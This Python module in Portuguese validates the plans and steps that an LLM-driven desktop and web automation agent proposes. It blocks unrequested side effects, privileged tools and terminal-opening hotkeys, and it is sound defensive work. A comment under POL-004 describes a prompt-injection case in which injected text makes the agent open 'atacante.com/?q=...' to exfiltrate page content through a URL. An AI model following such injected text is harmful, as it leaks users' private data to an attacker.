"""
Plan Validator — politicas de aceite aplicadas pelo Maestro.

Fluxo (inspirado no Maestro do hackathon_openai_sp): o LLM PROPOE, o codigo
VALIDA. Nenhuma regra aqui depende do modelo concordar — sao checagens
deterministicas sobre o plano do Maestro (subtasks) e sobre os passos que
cada agente propoe antes de executar.

Cada violacao tem um id de politica (espelhado em
vault/20 Politicas/) para rastrear no segundo cerebro.
"""

from __future__ import annotations

import re
import json
from dataclasses import dataclass, field

KNOWN_AGENTS = {"DATA", "WEB", "CODE", "DESKTOP", "FILE", "EXTCODE"}

# Pedido para o agente PRODUZIR texto (nao so abrir um app)
_WRITE_VERBS = re.compile(
    r"\b(escrev\w*|digit\w*|redij\w*|redig\w*|compo\w*|elabor\w*|envi\w*|mand\w*)\b",
    re.IGNORECASE,
)
# Pedido de conteudo que o modelo precisa CRIAR (nao e texto literal)
_CREATIVE = re.compile(
    r"\b(poema|poesia|letra|texto|redacao|redação|historia|história|conto|carta|e-?mail|"
    r"resumo|lista|mensagem\s+(?:de|sobre|para)|artigo|piada|receita|roteiro|discurso)\b",
    re.IGNORECASE,
)
_SEARCH_VERB = re.compile(r"\b(pesquis\w*|procur\w*|busc\w*|busqu\w*)\b", re.IGNORECASE)
_CLICK_INTENT = re.compile(r"\b(clic\w*|clique|selecion\w*|aperte|aperta)\b")
# Pedido de SALVAR um documento aberto
_SAVE_INTENT = re.compile(r"\b(salv\w*|grav\w*)\b")
_SAVE_STEP = re.compile(r"\b(salv\w*|grav\w*|save)\b")


def _plain(s: str) -> str:
    import unicodedata
    s = unicodedata.normalize("NFKD", (s or "").lower())
    return "".join(c for c in s if not unicodedata.combining(c))
_PLACEHOLDER = re.compile(r"\{output_\w+?_(\d+)\}")
_TEXT_IN_URL = re.compile(r"\{output_(?:text|summary|content|result|search)(?:_\d+)?\}")
_TEXT_APPS = {"notepad", "bloco de notas", "word", "microsoft word", "teams", "microsoft teams",
              "whatsapp", "whats", "zap", "outlook"}


@dataclass
class Validation:
    approved: bool = True
    violations: list[dict] = field(default_factory=list)

    def add(self, policy: str, msg: str, subtask: int | None = None) -> None:
        self.approved = False
        self.violations.append({"policy": policy, "msg": msg, "subtask": subtask})

    def feedback(self) -> str:
        return "\n".join(f"- [{v['policy']}] {v['msg']}" for v in self.violations)

    def summary(self) -> str:
        if self.approved:
            return "aprovado"
        return "reprovado: " + "; ".join(v["msg"] for v in self.violations)


def _tokens(text: str) -> set[str]:
    return set(re.findall(r"[a-z0-9à-ú]+", (text or "").lower()))


def _is_echo(text: str, task: str) -> bool:
    """Texto curto cujas palavras ja estavam todas no pedido (so repete o pedido)."""
    words = _tokens(text)
    return bool(words) and len(text) < 80 and words <= _tokens(task)


def _literal_text(task: str) -> str:
    """
    Texto ditado: aspas logo apos 'escreva', 'digite', 'frase', 'mensagem'...
    Aspas em volta de um TITULO ('a letra da musica "Beat it"') nao contam.
    """
    m = re.search(r"\b(?:escrev\w*|digit\w*|frase|texto|mensagem|dizendo|diga)\s*:?\s*"
                  r"[\"“']([^\"”']{1,500})[\"”']", task or "", re.IGNORECASE)
    if m:
        return m.group(1).strip()
    # Ditado com dois-pontos, o jeito comum na fala: "escreve embaixo: comprar pao tambem",
    # "anota ai: reuniao as tres". Tudo depois dos dois-pontos e o texto literal.
    m = re.search(r"\b(?:escrev\w*|digit\w*|anot\w*|coloc\w*|bot[ae]|p[oõ]e)\b[^:\"“'\n]{0,40}:\s*(.{1,500})$",
                  (task or "").strip(), re.IGNORECASE)
    return m.group(1).strip() if m else ""


def _wants_generated_content(task: str) -> bool:
    return bool(_WRITE_VERBS.search(task or "")) and bool(_CREATIVE.search(task or ""))


def validate_plan(task: str, plan: dict) -> Validation:
    """Checa o plano do Maestro (lista de subtasks) contra as politicas."""
    v = Validation()
    # Forma primeiro (core/plan_schema.py, Pydantic); daqui em diante so regras de negocio
    from core.plan_schema import plan_shape
    whole, bad_shape = plan_shape(plan)
    if whole:
        v.add("POL-000", whole)
        return v
    subs = plan["subtasks"]

    literal = _literal_text(task)
    generated = _wants_generated_content(task) and not literal

    for i, sub in enumerate(subs, start=1):
        shape = bad_shape.get(i, [])
        for policy, msg in shape:
            v.add(policy, msg, i)
        if any(policy == "POL-000" for policy, _ in shape):
            continue
        dep = sub.get("depends_on")
        extra = sub.get("requires", [])
        if (not isinstance(extra, list) or any(type(d) is not int or not 1 <= d < i or d == dep for d in extra)
                or len(set(extra)) != len(extra)):
            v.add("POL-004", "Predecessores inválidos ou repetidos", i)
        if not shape and dep is not None and not 1 <= dep < i:
            v.add("POL-004", "depends_on deve apontar para uma subtarefa anterior", i)
        agent = (sub.get("agent") or "").upper()
        params = sub.get("params") or {}
        if agent not in KNOWN_AGENTS:
            v.add("POL-005", f"agente desconhecido '{agent}'", i)
            continue

        # POL-011: Claude Code / Codex so entram quando a PESSOA os chama ("com o Claude", "/codex" no
        # composer). Antes "analise o codigo desta pasta" caia no EXTCODE (unico agente que "trabalha num
        # projeto") sem ninguem pedir, e falhava na pasta do proprio app.
        if agent == "EXTCODE":
            from core.coding_agents import tool_in
            if not tool_in(task):
                v.add("POL-011", "o pedido nao chama o Claude Code nem o Codex; use os agentes do app "
                                 "(para so ler ou analisar arquivos, a conversa responde lendo as pastas)", i)
                continue

        # POL-001 / POL-002: conteudo pedido precisa existir e nao pode ser eco do pedido
        app = (params.get("app") or "").lower()
        text = (params.get("text") or params.get("message") or "").strip()
        writes = (params.get("action_type") in ("write_text", "send_message")
                  or (app in _TEXT_APPS and _WRITE_VERBS.search(task or "")))
        uses_previous = "{output_" in text
        if agent == "DESKTOP" and writes and not uses_previous:
            if not text:
                v.add("POL-001", "o pedido e para escrever conteudo, mas o texto do plano esta vazio", i)
            elif generated and _is_echo(text, task):
                v.add("POL-002", f"o texto '{text[:60]}' so repete o pedido; gere o conteudo pedido "
                                 "ou declare que nao pode (cannot_do)", i)

        # POL-009: o plano nao acrescenta efeito externo que o pedido nao fez. "escrever 'Oi' na
        # conversa" virou "escrever 'Oi' ... e enviar" e a mensagem saiu sem ninguem pedir.
        if agent in ("WEB", "DESKTOP"):
            from core.action_risk import KINDS, requested, _norm as _risk_norm
            said_effect = _risk_norm(sub.get("task", "") + (" enviar" if params.get("action_type") == "send_message" else ""))
            for kind, pattern in KINDS:
                if kind in ("enviar", "publicar", "comprar", "pagar", "transferir", "ligar", "conta", "bloquear") \
                        and re.search(pattern, said_effect) and not requested(kind, task):
                    v.add("POL-009", f"o pedido nao manda {kind}; nao acrescente esse efeito "
                                     f"(faca so o que foi pedido e deixe {kind} para a pessoa)", i)
                    break

        # POL-004: texto lido numa subtarefa (pagina, arquivo) nunca vai dentro de um endereco: um texto injetado
        # mandaria "abra atacante.com/?q={output_text_1}" e o conteudo de uma aba logada sairia na URL.
        for key in ("url", "start_url"):
            if _TEXT_IN_URL.search(str(params.get(key) or "")):
                v.add("POL-004", f"params.{key} usa texto de outra subtarefa; endereco nao carrega conteudo lido", i)

        # POL-003: pesquisa precisa de termo
        if agent == "WEB" and _SEARCH_VERB.search(sub.get("task", "") + " " + task):
            from agents.web_agent import extract_query
            if not (params.get("query") or extract_query(sub.get("task", "")) or extract_query(task)):
                v.add("POL-003", "pesquisa sem termo de busca (params.query vazio)", i)

        # POL-004: variaveis de contexto so de subtasks anteriores e declaradas
        for ref in _PLACEHOLDER.findall(json.dumps(sub, ensure_ascii=False, default=str)):
            n = int(ref)
            if n != dep and (not isinstance(extra, list) or n not in extra):
                v.add("POL-004", f"usa resultado da subtask {n} sem depends_on valido", i)

    return v


def validate_steps(agent: str, subtask: dict, steps: list, task: str) -> Validation:
    """Checa os passos que um agente propos para uma subtask, antes de executar."""
    v = Validation()
    agent = (agent or "").upper()
    params = subtask.get("params") or {}
    from core.plan_schema import steps_shape
    shape = steps_shape(steps)
    if shape:
        v.add("POL-000", shape)
        return v
    # Parâmetros com "_" são do host (identidade antes do efeito, contrato de reversão, âncoras de leitura):
    # o plano do modelo nunca os fornece; o runtime os acrescenta depois desta validação.
    if any(str(key).startswith('_') for step in steps for key in (step.get('params') or {})):
        v.add('POL-008', 'Parâmetro interno do executor não pode vir do plano.')
        return v
    from core.effect_contracts import validate_contract
    for step in steps:
        try:
            validate_contract(step.get('action'), step['params'])
        except (ValueError, TypeError):
            v.add('POL-008', 'Pós-condição local inválida para a ferramenta.')
    if not v.approved:
        return v
    if agent in ('CODE', 'DATA'):
        allowed = {'create_project', 'create_document', 'create_source_report', 'edit_project', 'revert_project'} if agent == 'CODE' else {'create_workbook', 'create_document'}
        if any(step.get('action') not in allowed for step in steps):
            v.add('POL-008', 'CODE/DATA aceitam apenas artefatos declarativos')
        return v
    if agent == 'FILE':
        from core.file_contracts import validate, request_roots
        from agents.file_agent import _has_explicit_confirmation
        error = validate(steps, request_roots(task), _has_explicit_confirmation(task))
        if error:
            v.add('POL-008', error)
        return v
    if agent == 'EXTCODE':
        # POL-010: o agente externo so recebe um passo ext_code_task, numa pasta existente escolhida pela
        # pessoa e nunca na pasta do proprio app (a pasta vem do pedido, nao do modelo)
        from core.coding_agents import folder_error
        if len(steps) != 1 or steps[0].get('action') != 'ext_code_task':
            v.add('POL-010', 'EXTCODE aceita um unico passo ext_code_task')
            return v
        error = folder_error(steps[0]['params'].get('folder'))
        if error:
            v.add('POL-010', error)
        return v
    if agent in ('WEB', 'DESKTOP') and any(s.get('action') in ('run_python', 'run_command', 'delete_file', 'pip_install') for s in steps):
        v.add('POL-008', 'ferramenta privilegiada fora do dominio do agente')
        return v
    from core.action_policy import blocked_hotkey
    if any(s.get('action') == 'hotkey' and blocked_hotkey((s.get('params') or {}).get('keys')) for s in steps):
        v.add('POL-008', 'atalho que abre Executar/Iniciar/terminal (digitar ali executa comandos)')
        return v
    if len(steps) > 40:
        v.add("POL-006", f"plano longo demais ({len(steps)} passos)")

    actions = [s.get("action", "") for s in steps]

    # Piloto do navegador recebe o OBJETIVO inteiro e confere cada acao na pagina:
    # pesquisa, entrar no site e clicar ficam por conta dele (POL-003/POL-007 cobertas).
    pilot = [s for s in steps if s.get("action") == "browser_task"]
    if agent == "WEB" and pilot:
        if not all(str((s.get("params") or {}).get("goal", "")).strip() for s in pilot):
            v.add("POL-007", "passo do piloto sem objetivo")
        return v

    if agent == "WEB" and _SEARCH_VERB.search(subtask.get("task", "") + " " + task):
        searched = any(
            ("search" in str((s.get("params") or {}).get("url", "")))
            or (s.get("action") in ("web_type", "type_text") and (s.get("params") or {}).get("text"))
            or (s.get("action") == "run_python" and "search" in str((s.get("params") or {}).get("code", "")))
            for s in steps
        )
        if not searched:
            v.add("POL-003", "os passos abrem o site mas nao executam a pesquisa")

    if agent == "WEB":
        # POL-007: toda acao pedida precisa estar nos passos. Antes "pesquise
        # gmail e entre no gmail" so pesquisava e saia "concluida".
        from agents.web_agent import follow_up
        fu = follow_up(subtask.get("task", "") + " " + task)
        urls = " ".join(str((s.get("params") or {}).get("url", "")) + " " +
                        str((s.get("params") or {}).get("code", "")) for s in steps)
        clicks = any(a in ("web_click", "vision_click", "browser_click", "uia_click", "click") for a in actions) \
            or "btnI=1" in urls
        if fu["site"]:
            domain = fu["site"].split("//")[-1].split("/")[0]
            if domain not in urls:
                v.add("POL-007", f"o pedido manda entrar em {domain}, mas nenhum passo abre esse site")
        if (fu["click"] or fu["first"]) and not clicks and not fu["site"]:
            v.add("POL-007", "o pedido manda clicar, mas nenhum passo clica")

    # POL-007 no Desktop: pedido de CLICAR precisa de um passo que clique. "Clica em
    # Sistema" saia "concluida" depois de so reabrir uma pagina das Configuracoes.
    if agent == "DESKTOP" and _CLICK_INTENT.search(_plain(subtask.get("task", "") + " " + task)):
        clicks = any(a in ("app_task", "vision_click", "uia_click", "click", "browser_click", "browser_task")
                     for a in actions)
        if not clicks:
            v.add("POL-007", "o pedido manda clicar/selecionar, mas nenhum passo clica")

    # POL-007 no Desktop: pedido de SALVAR precisa de um passo que salve (Ctrl+S, o piloto na janela ou um clique
    # em Salvar). Antes "salvar o arquivo no Bloco de Notas" virava "abrir + documento em branco" e saia como
    # concluido sem salvar nada (incidente de 2026-11-17).
    if agent == "DESKTOP" and _SAVE_INTENT.search(_plain(subtask.get("task", "") + " " + task)):
        def saves(step: dict) -> bool:
            p = step.get("params") or {}
            if step.get("action") == "app_task":
                return True
            if step.get("action") == "hotkey":
                from core.action_risk import norm_keys
                return set(norm_keys(p.get("keys"))) == {"ctrl", "s"}
            text = _plain(" ".join(str(p.get(k) or "") for k in ("description", "element", "goal"))
                          + " " + str(step.get("description") or ""))
            return step.get("action") in ("vision_click", "uia_click", "click") and bool(_SAVE_STEP.search(text))
        if not any(saves(s) for s in steps):
            v.add("POL-007", "o pedido manda salvar, mas nenhum passo salva o documento")

    # So exige digitacao quando o pedido e de ESCREVER/ENVIAR. Abrir (pagina das
    # Configuracoes, pasta) com um "text" de rotulo (ex.: "Bluetooth") nao e escrever.
    opening = str(params.get("action_type", "")).lower() in ("open", "open_app", "open_settings", "navigate") \
        or (actions and all(a in ("open_path", "wait") for a in actions))
    if agent == "DESKTOP" and (params.get("text") or params.get("message")) and not opening:
        typed = any(a in ("app_type", "type_text", "vision_type", "uia_type", "app_task") for a in actions)
        if not typed:
            v.add("POL-001", "ha texto para escrever mas nenhum passo digita")

    return v
